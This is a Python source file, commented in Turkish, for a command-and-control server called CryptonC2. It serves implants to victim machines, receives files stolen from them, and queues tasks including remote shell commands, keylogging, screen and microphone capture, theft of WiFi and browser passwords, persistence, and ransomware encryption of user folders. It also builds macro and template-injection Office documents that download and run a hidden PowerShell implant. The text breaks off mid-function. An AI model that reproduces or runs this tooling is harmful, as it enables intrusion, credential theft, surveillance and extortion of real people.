#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
CryptonC2 v1.0 - Komuta ve Kontrol Merkezi
- HTTPS beacon sunucusu (8443)  : implantlar baglanir, gorev alir
- HTTP dosya sunucusu (8080)    : implant.py dagitimi + dosya transferi
- Makro dokuman uretici         : Word/Excel/PowerPoint (AV dostu)
- VirusTotal entegrasyonu       : uretilen dokumani taratip kanit uretir
- Tkinter operator paneli       : CamExp / EvilTwin ile ayni tema

Kullanim (Kali): python3 crypton_c2.py   (root gerekmez)
Kurban makinede: makro dokuman acilir -> implant otomatik baglanir
"""

import tkinter as tk
from tkinter import ttk, messagebox, scrolledtext, filedialog
import tkinter.simpledialog
import json
import os
import re
import shutil
import socket
import ssl
import subprocess
import tempfile
import threading
import time
import hashlib
import http.server
import urllib.request
import urllib.error

import docgen

CERT_DIR = os.path.join(tempfile.gettempdir(), "crypton_c2_certs")
HTTPS_PORT = 8443
HTTP_PORT = 8080
FILES_DIR = os.path.join(os.path.dirname(os.path.abspath(__file__)), "files")
RECEIVED_DIR = os.path.join(os.path.dirname(os.path.abspath(__file__)),
                            "received")
IMPLANT_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)),
                            "crypton_implant.py")
IMPLANT_EXE = os.path.join(os.path.dirname(os.path.abspath(__file__)),
                           "implant.exe")

VT_API_URL = "https://www.virustotal.com/api/v3"


def find_openssl():
    p = shutil.which("openssl")
    if p:
        return p
    for c in (r"C:\Program Files\Git\usr\bin\openssl.exe",
              r"C:\Program Files (x86)\Git\usr\bin\openssl.exe"):
        if os.path.exists(c):
            return c
    return None


def ensure_certs(log=None):
    crt = os.path.join(CERT_DIR, "server.crt")
    key = os.path.join(CERT_DIR, "server.key")
    if os.path.exists(crt) and os.path.exists(key):
        return crt, key
    openssl = find_openssl()
    if not openssl:
        if log:
            log("⚠ openssl bulunamadi - HTTPS beacon baslamaz. "
                "Kali: sudo apt install openssl")
        return None
    os.makedirs(CERT_DIR, exist_ok=True)
    cmd = (f'"{openssl}" req -x509 -newkey rsa:2048 -nodes '
           f'-keyout "{key}" -out "{crt}" -days 3650 '
           f'-subj "/CN=crypton-c2"')
    r = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    if r.returncode != 0:
        if log:
            log(f"⚠ Sertifika hatasi: {r.stderr[:200]}")
        return None
    if log:
        log("🔐 TLS sertifikasi uretildi (self-signed).")
    return crt, key


def get_local_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return "127.0.0.1"


# ------------------------------------------------------------
#  Sunucular
# ------------------------------------------------------------
APP = None   # main() icinde atanir


class BeaconHandler(http.server.BaseHTTPRequestHandler):
    """HTTPS 8443: implant beacon'lari + dosya servisi (tek port,
    ngrok tuzeliyle disaridan erisim icin yeterli)."""

    def _send_json(self, obj):
        data = json.dumps(obj).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def _serve_file(self, path, ctype="application/octet-stream"):
        try:
            with open(path, "rb") as fh:
                data = fh.read()
        except Exception:
            self.send_error(404)
            return
        self.send_response(200)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def _serve_implant(self, exe=False):
        try:
            if exe:
                self._serve_file(IMPLANT_EXE)
                return
            with open(IMPLANT_FILE, "r", encoding="utf-8") as fh:
                src = fh.read()
            src = src.replace("{{C2_HOST}}", APP.c2_ip.get().strip())
            data = src.encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "text/x-python")
            self.send_header("Content-Length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)
        except Exception:
            self.send_error(500)

    def do_GET(self):
        if self.path.startswith("/implant.py"):
            self._serve_implant(exe=False)
        elif self.path.startswith("/implant.exe"):
            self._serve_implant(exe=True)
        elif self.path.startswith("/file/"):
            name = os.path.basename(self.path[6:])
            self._serve_file(os.path.join(FILES_DIR, name))
        else:
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.end_headers()
            self.wfile.write(b"CryptonC2")

    def do_POST(self):
        if self.path == "/beacon":
            length = int(self.headers.get("Content-Length", 0) or 0)
            try:
                data = json.loads(self.rfile.read(length).decode(
                    "utf-8", "replace"))
            except Exception:
                self.send_error(400)
                return
            tasks = APP.handle_beacon(data, self.client_address[0])
            self._send_json({"tasks": tasks})
        elif self.path.startswith("/upload"):
            from urllib.parse import urlparse, parse_qs
            qs = parse_qs(urlparse(self.path).query)
            name = (qs.get("name", ["file.bin"])[0])[:128]
            iid = qs.get("id", ["?"])[0][:16]
            length = int(self.headers.get("Content-Length", 0) or 0)
            data = self.rfile.read(length)
            os.makedirs(RECEIVED_DIR, exist_ok=True)
            safe = re.sub(r"[^A-Za-z0-9._-]", "_", name)
            out = os.path.join(RECEIVED_DIR, f"{iid}_{safe}")
            with open(out, "wb") as fh:
                fh.write(data)
            APP.log(f"📥 {iid} dosya gonderdi: {safe} ({len(data)} bayt) "
                    f"-> {out}")
            APP.notify_upload(iid, out)
            self._send_json({"ok": True})
        else:
            self.send_error(404)

    def log_message(self, *a):
        pass


class PayloadHandler(http.server.BaseHTTPRequestHandler):
    """HTTP 8080: implant.py dagitimi, dosya ceke/gonderme."""

    def _serve_file(self, path, ctype="application/octet-stream"):
        try:
            with open(path, "rb") as fh:
                data = fh.read()
        except Exception:
            self.send_error(404)
            return
        self.send_response(200)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def do_GET(self):
        if self.path.startswith("/implant.py"):
            self._serve_implant()
        elif self.path.startswith("/implant.exe"):
            if os.path.exists(IMPLANT_EXE):
                self._serve_file(IMPLANT_EXE)
            else:
                self.send_error(404)
        elif self.path.startswith("/file/"):
            name = os.path.basename(self.path[6:])
            path = os.path.join(FILES_DIR, name)
            self._serve_file(path)
        else:
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.end_headers()
            self.wfile.write(b"CryptonC2 file service")

    def do_POST(self):
        if self.path.startswith("/upload"):
            from urllib.parse import urlparse, parse_qs
            qs = parse_qs(urlparse(self.path).query)
            name = (qs.get("name", ["file.bin"])[0])[:128]
            iid = qs.get("id", ["?"])[0][:16]
            length = int(self.headers.get("Content-Length", 0) or 0)
            data = self.rfile.read(length)
            os.makedirs(RECEIVED_DIR, exist_ok=True)
            safe = re.sub(r"[^A-Za-z0-9._-]", "_", name)
            out = os.path.join(RECEIVED_DIR, f"{iid}_{safe}")
            with open(out, "wb") as fh:
                fh.write(data)
            APP.log(f"📥 {iid} dosya gonderdi: {safe} ({len(data)} bayt) "
                    f"-> {out}")
            APP.notify_upload(iid, out)
            self.send_response(200)
            self.end_headers()
        else:
            self.send_error(404)

    def _serve_implant(self):
        try:
            with open(IMPLANT_FILE, "r", encoding="utf-8") as fh:
                src = fh.read()
        except Exception:
            self.send_error(500)
            return
        src = src.replace("{{C2_HOST}}", APP.c2_ip.get().strip())
        data = src.encode("utf-8")
        self.send_response(200)
        self.send_header("Content-Type", "text/x-python")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def log_message(self, *a):
        pass


# ------------------------------------------------------------
#  GUI
# ------------------------------------------------------------
class CryptonC2App:
    # CamExp / EvilTwin ile ayni tema
    C_BG      = "#0d1117"
    C_PANEL   = "#161b22"
    C_PANEL2  = "#1c2128"
    C_BORDER  = "#30363d"
    C_TEXT    = "#e6edf3"
    C_DIM     = "#8b949e"
    C_ACCENT  = "#00ff41"
    C_BLUE    = "#58a6ff"
    C_YELLOW  = "#d29922"
    C_RED     = "#f85149"

    def __init__(self, root):
        self.root = root
        root.title("CryptonC2 v1.0 — Komuta ve Kontrol Merkezi")
        root.geometry("1060x860")
        root.minsize(940, 720)
        root.configure(bg=self.C_BG)

        self.implants = {}          # id -> {info, ip, last}
        self.tasks = {}             # id -> [task, ...]
        self.lock = threading.Lock()
        self.servers = []
        self.running = False
        self.tunnel = None        # ngrok / cloudflare (host, port)
        self.geo = {}             # iid -> (lat, lon, "sehir, ulke")
        self.ransom_keys = {}     # iid -> anahtar (hex)
        self.live_on = False
        self.live_win = None
        self.live_iid = None
        self.live_lbl = None
        self.live_photo = None
        self.jobs = []            # zamanlanmis gorevler
        self.last_iid = None      # son secilen implant (secim kaybolursa)
        self.outbuf = {}          # iid -> [(etiket, metin)] cikti gecmisi
        self.vt_cancel = threading.Event()

        self.setup_ui()
        self.log("ℹ C2 hazir — 'Sunucuyu Baslat' ile beacon kanalini ac.")

    # ---------- UI ----------
    def setup_ui(self):
        s = ttk.Style()
        s.theme_use("clam")
        s.configure("TFrame", background=self.C_BG)
        s.configure("Panel.TFrame", background=self.C_PANEL)
        s.configure("TLabel", background=self.C_BG, foreground=self.C_TEXT,
                    font=("Segoe UI", 10))
        s.configure("Panel.TLabel", background=self.C_PANEL,
                    foreground=self.C_TEXT, font=("Segoe UI", 10))
        s.configure("Title.TLabel", background=self.C_BG,
                    foreground=self.C_ACCENT,
                    font=("Segoe UI Semibold", 13))
        s.configure("Dim.TLabel", background=self.C_PANEL,
                    foreground=self.C_DIM, font=("Segoe UI", 9))
        s.configure("Status.TLabel", background=self.C_PANEL2,
                    foreground=self.C_DIM, font=("Consolas", 9))
        s.configure("Crypton.TButton", background="#238636",
                    foreground="#ffffff", font=("Segoe UI Semibold", 10),
                    borderwidth=0, focusthickness=0, padding=(14, 7))
        s.map("Crypton.TButton",
              background=[("active", "#2ea043"), ("disabled", "#21262d")],
              foreground=[("disabled", "#6e7681")])
        s.configure("Danger.TButton", background="#b62324",
                    foreground="#ffffff", font=("Segoe UI Semibold", 10),
                    borderwidth=0, focusthickness=0, padding=(14, 7))
        s.map("Danger.TButton",
              background=[("active", "#da3633"), ("disabled", "#21262d")])
        s.configure("Blue.TButton", background="#1f6feb",
                    foreground="#ffffff", font=("Segoe UI Semibold", 10),
                    borderwidth=0, focusthickness=0, padding=(14, 7))
        s.map("Blue.TButton",
              background=[("active", "#388bfd"), ("disabled", "#21262d")])
        s.configure("Ghost.TButton", background=self.C_PANEL2,
                    foreground=self.C_TEXT, font=("Segoe UI", 9),
                    borderwidth=0, padding=(10, 5))
        s.map("Ghost.TButton", background=[("active", self.C_BORDER)])
        s.configure("TEntry", fieldbackground=self.C_PANEL2,
                    foreground=self.C_TEXT, insertcolor=self.C_TEXT,
                    bordercolor=self.C_BORDER, lightcolor=self.C_BORDER,
                    darkcolor=self.C_BORDER, padding=5)
        s.map("TEntry", bordercolor=[("focus", self.C_BLUE)])
        s.configure("TRadiobutton", background=self.C_PANEL,
                    foreground=self.C_TEXT, focuscolor=self.C_ACCENT,
                    font=("Segoe UI", 9))
        s.map("TRadiobutton", background=[("active", self.C_PANEL)])
        s.configure("TNotebook", background=self.C_BG, borderwidth=0,
                    tabmargins=[10, 6, 10, 0])
        s.configure("TNotebook.Tab", background=self.C_PANEL,
                    foreground=self.C_DIM, font=("Segoe UI Semibold", 10),
                    padding=(18, 8), borderwidth=0)
        s.map("TNotebook.Tab",
              background=[("selected", self.C_PANEL2)],
              foreground=[("selected", self.C_ACCENT)])
        s.configure("Treeview", background=self.C_PANEL2,
                    foreground=self.C_TEXT, fieldbackground=self.C_PANEL2,
                    rowheight=26, font=("Consolas", 9), borderwidth=0)
        s.configure("Treeview.Heading", background=self.C_PANEL,
                    foreground=self.C_ACCENT,
                    font=("Segoe UI Semibold", 9), borderwidth=0,
                    padding=(6, 6))
        s.map("Treeview", background=[("selected", "#1f6feb")],
              foreground=[("selected", "#ffffff")])

        head = tk.Frame(self.root, bg=self.C_BG)
        head.pack(fill="x", padx=14, pady=(8, 2))
        ttk.Label(head, text="🎛 CryptonC2", style="Title.TLabel"
                  ).pack(side="left")
        tk.Label(head, text="v1.0", bg=self.C_PANEL, fg=self.C_ACCENT,
                 font=("Consolas", 9, "bold"), padx=8, pady=2,
                 highlightthickness=1, highlightbackground=self.C_BORDER
                 ).pack(side="left", padx=8)

        tk.Frame(self.root, bg=self.C_BORDER, height=1).pack(
            fill="x", padx=14, pady=4)

        nb = ttk.Notebook(self.root)
        nb.pack(fill="both", expand=True, padx=14, pady=6)
        tab_impl = ttk.Frame(nb, style="Panel.TFrame")
        tab_files = ttk.Frame(nb)
        tab_payload = ttk.Frame(nb, style="Panel.TFrame")
        tab_keylog = ttk.Frame(nb)
        tab_log = ttk.Frame(nb)
        nb.add(tab_impl, text="  İmplantlar  ")
        nb.add(tab_files, text="  Dosyalar  ")
        nb.add(tab_payload, text="  Payload Üretici  ")
        nb.add(tab_keylog, text="  Keylogger  ")
        nb.add(tab_log, text="  Loglar  ")

        self.build_implant_tab(tab_impl)
        self.build_file_tab(tab_files)
        self.build_payload_tab(tab_payload)
        self.build_keylog_tab(tab_keylog)
        self.build_log_tab(tab_log)

        self.status_bar = ttk.Label(self.root,
                                    text="● Hazir — sunucu kapali",
                                    style="Status.TLabel", anchor="w",
                                    padding=(12, 6))
        self.status_bar.pack(fill="x", side="bottom")

    def build_implant_tab(self, f):
        # sunucu cubugu
        srv = tk.Frame(f, bg=self.C_PANEL)
        srv.pack(fill="x", padx=12, pady=(12, 8))
        self.start_srv_btn = ttk.Button(srv, text="▶  SUNUCUYU BAŞLAT",
                                        style="Crypton.TButton",
                                        command=self.toggle_server)
        self.start_srv_btn.pack(side="left", padx=(0, 10))
        ttk.Button(srv, text="🌍 ngrok Tüneli", style="Ghost.TButton",
                   command=self.start_ngrok).pack(side="left", padx=(0, 10))
        ttk.Label(srv, text="C2 IP:", style="Panel.TLabel"
                  ).pack(side="left", padx=(0, 4))
        self.c2_ip = tk.StringVar(value=get_local_ip())
        ttk.Entry(srv, textvariable=self.c2_ip, width=16).pack(
            side="left", padx=(0, 10))
        ttk.Label(srv,
                  text=f"tek port: https://IP:{HTTPS_PORT} "
                       f"(beacon + dosya + implant.exe)",
                  style="Dim.TLabel").pack(side="left")

        # implant tablosu
        wrap = tk.Frame(f, bg=self.C_BG)
        wrap.pack(fill="both", expand=True, padx=12, pady=(0, 6))
        cols = ("ID", "IP", "Kullanıcı", "OS", "Son Beacon", "Durum")
        self.tree = ttk.Treeview(wrap, columns=cols, show="headings",
                                 height=7)
        for c, w, a in zip(cols, (90, 130, 140, 240, 110, 130), "wwwwwc"):
            self.tree.heading(c, text=c, anchor=a)
            self.tree.column(c, width=w, anchor=a)
        self.tree.pack(side="left", fill="both", expand=True)
        self.tree.tag_configure("live", foreground=self.C_ACCENT)
        self.tree.tag_configure("idle", foreground=self.C_YELLOW)
        self.tree.bind("<<TreeviewSelect>>", self.on_select_implant)

        # komut cubugu
        cmdf = tk.Frame(f, bg=self.C_PANEL)
        cmdf.pack(fill="x", padx=12, pady=(0, 6))
        ttk.Label(cmdf, text="Komut:", style="Panel.TLabel"
                  ).pack(side="left", padx=(0, 6))
        self.cmd_entry = ttk.Entry(cmdf)
        self.cmd_entry.pack(side="left", fill="x", expand=True, padx=(0, 8))
        self.cmd_entry.bind("<Return>", lambda e: self.send_exec())
        ttk.Button(cmdf, text="▶  Çalıştır", style="Crypton.TButton",
                   command=self.send_exec).pack(side="left", padx=(0, 8))

        # birincil islemler
        btnrow = tk.Frame(f, bg=self.C_PANEL)
        btnrow.pack(fill="x", padx=12, pady=(0, 4))
        ttk.Button(btnrow, text="📸  Ekran Görüntüsü", style="Blue.TButton",
                   command=self.send_screenshot).pack(side="left",
                                                      padx=(0, 6))
        ttk.Button(btnrow, text="📂  Klasör Listele", style="Crypton.TButton",
                   command=self.ask_ls).pack(side="left", padx=(0, 6))
        ttk.Button(btnrow, text="🎥  Canlı Ekran", style="Blue.TButton",
                   command=self.toggle_live).pack(side="left", padx=(0, 6))
        ttk.Button(btnrow, text="📥  Dosya Çek", style="Ghost.TButton",
                   command=self.ask_download).pack(side="left", padx=(0, 6))
        ttk.Button(btnrow, text="📤  Dosya Gönder", style="Ghost.TButton",
                   command=self.ask_fetch).pack(side="left")

        # kategorili arac menusu (genislik sorununa cozum)
        self.tools_btn = tk.Menubutton(
            f, text="⚙  ARAÇLAR ▾", bg=self.C_PANEL2, fg=self.C_TEXT,
            activebackground=self.C_BORDER, activeforeground=self.C_ACCENT,
            relief="flat", font=("Segoe UI Semibold", 10), padx=14, pady=7)
        m = tk.Menu(self.tools_btn, tearoff=0, bg=self.C_PANEL2,
                    fg=self.C_TEXT, activebackground=self.C_BORDER,
                    activeforeground=self.C_ACCENT, font=("Segoe UI", 9))

        def _sub(label, items):
            sm = tk.Menu(m, tearoff=0, bg=self.C_PANEL2, fg=self.C_TEXT,
                         activebackground=self.C_BORDER,
                         activeforeground=self.C_ACCENT,
                         font=("Segoe UI", 9))
            for t, c in items:
                sm.add_command(label=t, command=c)
            m.add_cascade(label=label, menu=sm)

        m.add_command(label="📸 Ekran Görüntüsü",
                      command=self.send_screenshot)
        _sub("🔍 Keşif", [
            ("📂 Klasör Listele", self.ask_ls),
            ("⚙ Süreçler (tasklist)",
             lambda: self.send_simple("tasklist", "")),
            ("🌐 Ağ Bağlantıları (netstat)",
             lambda: self.send_simple("netstat", "")),
            ("📋 Pano İçeriği", lambda: self.send_simple("clip", "")),
        ])
        _sub("🔑 Kimlik Bilgileri", [
            ("WiFi Şifreleri", lambda: self.send_simple("wifi", "")),
            ("Tarayıcı Şifreleri (Chrome/Edge)",
             lambda: self.send_simple("browsers", "")),
        ])
        _sub("💥 Saldırı", [
            ("🎤 Mikrofon Kaydı", self.ask_mic),
            ("💰 Ransom (klasör/dosya)", self.ask_ransom),
            ("🔓 Deşifre Et", self.ask_decrypt),
        ])
        _sub("🛠 Sistem", [
            ("⌨ Keylogger AÇ", lambda: self.send_simple("keylog", "on")),
            ("⌨ Keylogger KAPAT",
             lambda: self.send_simple("keylog", "off")),
            ("🔒 Kalıcılık Kur", lambda: self.send_simple("persist", "")),
            ("📡 USB Alarmı", lambda: self.send_simple("usb", "on")),
            ("🗺 Konum Haritası", self.open_map),
            ("⏰ Görev Planla", self.plan_job),
            ("⏹ Implantı Kapat", lambda: self.send_simple("die", "")),
        ])
        self.tools_btn.configure(menu=m)
        self.tools_btn.pack(side="left", padx=(0, 6))
        ttk.Label(f, text="Sonuçlar 'Seçili implant çıktısı' panelinde "
                          "etiketli listelenir (▶ komut, 📋 Pano, "
                          "💰 Ransom...)", style="Dim.TLabel"
                  ).pack(anchor="w", padx=12, pady=(2, 0))

        ttk.Label(f, text="Komut örnekleri:  dir  •  "
                          "whoami  •  PS> Get-Process  •  "
                          "download C:\\Users\\ali\\Desktop\\notlar.txt",
                  style="Dim.TLabel").pack(anchor="w", padx=12, pady=(0, 4))

        # cikti paneli
        ttk.Label(f, text="Seçili implant çıktısı:", style="Dim.TLabel"
                  ).pack(anchor="w", padx=12)
        self.out_box = scrolledtext.ScrolledText(
            f, bg=self.C_PANEL2, fg=self.C_TEXT, font=("Consolas", 9),
            state="disabled", bd=0, height=8, padx=8, pady=6)
        self.out_box.pack(fill="both", expand=True, padx=12, pady=(2, 12))

    def build_file_tab(self, f):
        """Hedefteki klasorleri gezinme paneli."""
        bar = tk.Frame(f, bg=self.C_PANEL)
        bar.pack(fill="x", padx=12, pady=(12, 6))
        ttk.Label(bar, text="Yol:", style="Panel.TLabel"
                  ).pack(side="left", padx=(0, 6))
        self.file_path_var = tk.StringVar(value="C:\\Users\\")
        e = ttk.Entry(bar, textvariable=self.file_path_var)
        e.pack(side="left", fill="x", expand=True, padx=(0, 8))
        e.bind("<Return>", lambda ev: self.browse_path())
        ttk.Button(bar, text="📂  Git", style="Crypton.TButton",
                   command=self.browse_path).pack(side="left", padx=(0, 6))
        ttk.Button(bar, text="⬆  Üst Klasör", style="Ghost.TButton",
                   command=self.browse_up).pack(side="left")
        ttk.Label(f, text="Çift tıkla → klasöre gir  •  gezinme gecikmesi "
                          "~5 sn (beacon aralığı)", style="Dim.TLabel"
                  ).pack(anchor="w", padx=12, pady=(0, 4))

        wrap = tk.Frame(f, bg=self.C_BG)
        wrap.pack(fill="both", expand=True, padx=12, pady=(0, 12))
        cols = ("Ad", "Tür", "Boyut")
        self.file_tree = ttk.Treeview(wrap, columns=cols, show="headings",
                                      height=14)
        for c, w, a in zip(cols, (420, 100, 140), "wwe"):
            self.file_tree.heading(c, text=c, anchor=a)
            self.file_tree.column(c, width=w, anchor=a)
        vsb = ttk.Scrollbar(wrap, orient="vertical",
                            command=self.file_tree.yview)
        self.file_tree.configure(yscrollcommand=vsb.set)
        self.file_tree.pack(side="left", fill="both", expand=True)
        vsb.pack(side="right", fill="y")
        self.file_tree.tag_configure("dir", foreground=self.C_BLUE)
        self.file_tree.bind("<Double-1>", self.on_file_open)
        self.cur_dir = {}        # iid -> hedefteki aktif yol
        self.row_paths = {}      # tree item -> hedefteki tam yol

    def build_payload_tab(self, f):
        box = tk.Frame(f, bg=self.C_PANEL, highlightthickness=1,
                       highlightbackground=self.C_BORDER)
        box.pack(fill="x", padx=12, pady=(12, 8))
        ttk.Label(box, text="MAKRO DOKUMAN ÜRETİCİ", style="Dim.TLabel"
                  ).pack(anchor="w", padx=12, pady=(10, 2))

        row1 = tk.Frame(box, bg=self.C_PANEL)
        row1.pack(fill="x", padx=12, pady=(4, 6))
        self.doc_kind = tk.StringVar(value="word")
        for text, val in (("📄 Word (.docm)", "word"),
                          ("📊 Excel (.xlsm)", "excel"),
                          ("📽 PowerPoint (.pptm)", "powerpoint")):
            ttk.Radiobutton(row1, text=text, variable=self.doc_kind,
                            value=val).pack(side="left", padx=(0, 14))
        ttk.Label(row1, text="Dosya adı (boş = inandırıcı otomatik isim):",
                  style="Panel.TLabel").pack(side="left", padx=(10, 4))
        self.doc_name = ttk.Entry(row1, width=28)
        self.doc_name.pack(side="left")

        row1b = tk.Frame(box, bg=self.C_PANEL)
        row1b.pack(fill="x", padx=12, pady=(0, 6))
        ttk.Label(row1b, text="Dağıtım yöntemi:", style="Panel.TLabel"
                  ).pack(side="left", padx=(0, 6))
        self.doc_method = tk.StringVar(value="macro")
        ttk.Radiobutton(row1b, text="Makro dokümanı (kullanıcı 'Etkinleştir'"
                                    " der)",
                        variable=self.doc_method,
                        value="macro").pack(side="left", padx=(0, 14))
        ttk.Radiobutton(row1b, text="⚡ Şablon enjeksiyonu (.docx — makro "
                                    "uyarısı YOK!)",
                        variable=self.doc_method,
                        value="template").pack(side="left")
        ttk.Label(row1b, text="(sadece Word)", style="Dim.TLabel"
                  ).pack(side="left", padx=(8, 0))

        row2 = tk.Frame(box, bg=self.C_PANEL)
        row2.pack(fill="x", padx=12, pady=(4, 6))
        ttk.Label(row2, text="C2 URL (makro bunu okur):",
                  style="Panel.TLabel").pack(side="left", padx=(0, 6))
        self.payload_url = tk.StringVar(value="")
        ttk.Entry(row2, textvariable=self.payload_url, width=40
                  ).pack(side="left", padx=(0, 10))
        self.gen_btn = ttk.Button(row2, text="🔨  DOKÜMAN ÜRET",
                                  style="Crypton.TButton",
                                  command=self.generate_payload)
        self.gen_btn.pack(side="left", padx=(0, 8))
        ttk.Button(row2, text="🔬  VirusTotal Taraması",
                   style="Blue.TButton",
                   command=self.vt_scan_last).pack(side="left")

        ttk.Label(box, text="VBA makrosu dokümanın 'CryptonC2' özel "
                            "özelliğinden adresi okur, gizli PowerShell "
                            "implantı indirir, çalıştırır ve kalıcılık "
                            "kurar.", style="Dim.TLabel"
                  ).pack(anchor="w", padx=12, pady=(2, 10))

        ttk.Label(f, text="VirusTotal anahtarı: vt_key.txt (repo dışı)",
                  style="Dim.TLabel").pack(anchor="w", padx=12)

    def build_keylog_tab(self, f):
        self.keylog_box = scrolledtext.ScrolledText(
            f, bg=self.C_PANEL2, fg="#f9e2af", font=("Consolas", 10),
            state="disabled", bd=0, padx=10, pady=8)
        self.keylog_box.pack(fill="both", expand=True, padx=12, pady=12)
        ttk.Button(f, text="🗑  Kayıtları Temizle", style="Danger.TButton",
                   command=self.clear_keylog).pack(pady=(0, 10))

    def build_log_tab(self, f):
        self.log_box = scrolledtext.ScrolledText(
            f, bg=self.C_PANEL2, fg=self.C_TEXT,
            insertbackground=self.C_ACCENT, font=("Consolas", 10),
            state="disabled", bd=0, padx=10, pady=8)
        self.log_box.pack(fill="both", expand=True, padx=12, pady=12)
        for tag, color in (("ok", self.C_ACCENT), ("warn", self.C_YELLOW),
                           ("err", self.C_RED), ("info", self.C_BLUE),
                           ("plain", self.C_TEXT)):
            self.log_box.tag_configure(tag, foreground=color)

    # ---------- log / durum ----------
    def log(self, msg):
        def _app():
            try:
                self.log_box.configure(state="normal")
                tag = "plain"
                if any(e in msg for e in ("✅", "💥", "🔓", "💾", "✓",
                                          "🟢", "📥")):
                    tag = "ok"
                elif "⚠" in msg or "⌨" in msg or "📍" in msg:
                    tag = "warn"
                elif any(e in msg for e in ("✖", "❌", "hata", "Hata")):
                    tag = "err"
                elif any(e in msg for e in ("ℹ", "🎯", "▶", "👤", "🧬")):
                    tag = "info"
                self.log_box.insert("end",
                                    f"[{time.strftime('%H:%M:%S')}] "
                                    f"{msg}\n", tag)
                self.log_box.see("end")
                self.log_box.configure(state="disabled")
                self.status_bar.configure(text=f"● {msg}")
            except Exception:
                pass
        self.root.after(0, _app)

    # ---------- sunucu ----------
    def toggle_server(self):
        if self.running:
            self.stop_server()
        else:
            self.start_server()

    def start_server(self):
        if self.running:
            return
        certs = ensure_certs(log=self.log)
        if not certs:
            messagebox.showerror("Hata", "openssl bulunamadi! "
                                         "Kali: sudo apt install openssl")
            return
        if not self.c2_ip.get().strip():
            self.c2_ip.set(get_local_ip())
        if self.tunnel:
            self.payload_url.set(f"{self.tunnel[0]}:{self.tunnel[1]}")
        else:
            self.payload_url.set(f"{self.c2_ip.get().strip()}:{HTTPS_PORT}")
        try:
            crt, key = certs
            httpd = http.server.ThreadingHTTPServer(("0.0.0.0", HTTPS_PORT),
                                                    BeaconHandler)
            ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
            ctx.load_cert_chain(crt, key)
            httpd.socket = ctx.wrap_socket(httpd.socket, server_side=True)
            self.servers.append(httpd)
            threading.Thread(target=httpd.serve_forever,
                             daemon=True).start()

            httpd2 = http.server.ThreadingHTTPServer(("0.0.0.0", HTTP_PORT),
                                                     PayloadHandler)
            self.servers.append(httpd2)
            threading.Thread(target=httpd2.serve_forever,
                             daemon=True).start()
        except OSError as e:
            messagebox.showerror(
                "Hata", f"Port meşgul olabilir: {e}\n"
                        f"Kontrol: ss -tlnp | grep {HTTPS_PORT}")
            return
        self.running = True
        self.start_srv_btn.configure(text="⏹  SUNUCUYU DURDUR")
        base = (f"{self.tunnel[0]}:{self.tunnel[1]}" if self.tunnel
                else f"{self.c2_ip.get().strip()}:{HTTPS_PORT}")
        self.log(f"🟢 C2 aktif! beacon + dosya servisi: "
                 f"https://{base} (tek port)")
        self.log("ℹ Payload Uretici sekmesinden makro dokuman uret, "
                 "hedefe gonder, implant burada gorunecek.")

    def stop_server(self):
        for srv in self.servers:
            try:
                srv.shutdown()
                srv.server_close()
            except Exception:
                pass
        self.servers.clear()
        self.running = False
        self.start_srv_btn.configure(text="▶  SUNUCUYU BAŞLAT")
        self.log("⏹ Sunucu durduruldu. (Implantlar tekrar bağlanmayı "
                 "deneyecek)")

    # ---------- yeni ozellik metodlari (v1.2) ----------
    def ask_mic(self):
        sec = tk.simpledialog.askstring(
            "Mikrofon Kaydı", "Kaç saniye kayıt alınsın?",
            initialvalue="5", parent=self.root)
        if sec:
            try:
                sec = int(sec)
            except ValueError:
                sec = 5
            if self._queue_task({"cmd": "mic", "arg": str(sec)}):
                self.log(f"🎤 mikrofon kaydi istegi ({sec} sn) — "
                         f"received/ klasorune mic.wav dusecek")

    def ask_ransom(self):
        folder = tk.simpledialog.askstring(
            "Ransom Simülatörü", "Hedefte şifrelenecek klasör:",
            initialvalue=self.file_path_var.get() or "C:\\Users\\",
            parent=self.root)
        if not folder:
            return
        exts = tk.simpledialog.askstring(
            "Uzantılar", "Şifrelenecek uzantılar (virgülle):",
            initialvalue=".docx,.xlsx,.pdf,.jpg,.txt,.pptx",
            parent=self.root)
        if exts is None:
            return
        if self._queue_task({"cmd": "ransom",
                             "arg": f"{folder.strip()}|{exts.strip()}"}):
            self.log(f"💰 ransom görevi kuyruğa alındı: {folder} "
                     f"({exts}) — anahtar sonuçta dönecek")

    def ask_decrypt(self):
        folder = tk.simpledialog.askstring(
            "Deşifre Et", "Hedefteki klasör:",
            initialvalue=self.file_path_var.get() or "C:\\Users\\",
            parent=self.root)
        if not folder:
            return
        keys = list(self.ransom_keys.values())
        key = tk.simpledialog.askstring(
            "Anahtar", "Şifreleme anahtarı (hex):",
            initialvalue=(keys[-1] if keys else ""), parent=self.root)
        if not key:
            return
        if self._queue_task({"cmd": "decrypt",
                             "arg": f"{folder.strip()}|{key.strip()}"}):
            self.log("🔓 deşifre görevi kuyruğa alındı")

    def toggle_live(self):
        """Canlı ekran: 2.5 sn'de bir ekran görüntüsü ister, pencerede gösterir."""
        iid = self._selected_implant()
        if not iid:
            messagebox.showinfo("Bilgi", "Önce bir implant seç.")
            return
        if self.live_on:
            self.live_on = False
            self.log("🎥 Canlı ekran durduruldu.")
            return
        self.live_on = True
        self.live_iid = iid
        self.log(f"🎥 Canlı ekran PAYLAŞIMI başladı: {iid} "
                 f"(2.5 sn aralık) — tekrar basınca durur.")
        self._open_live_window()
        threading.Thread(target=self._live_loop, daemon=True).start()

    def _live_loop(self):
        while self.live_on:
            try:
                with self.lock:
                    self.tasks.setdefault(self.live_iid, []).append(
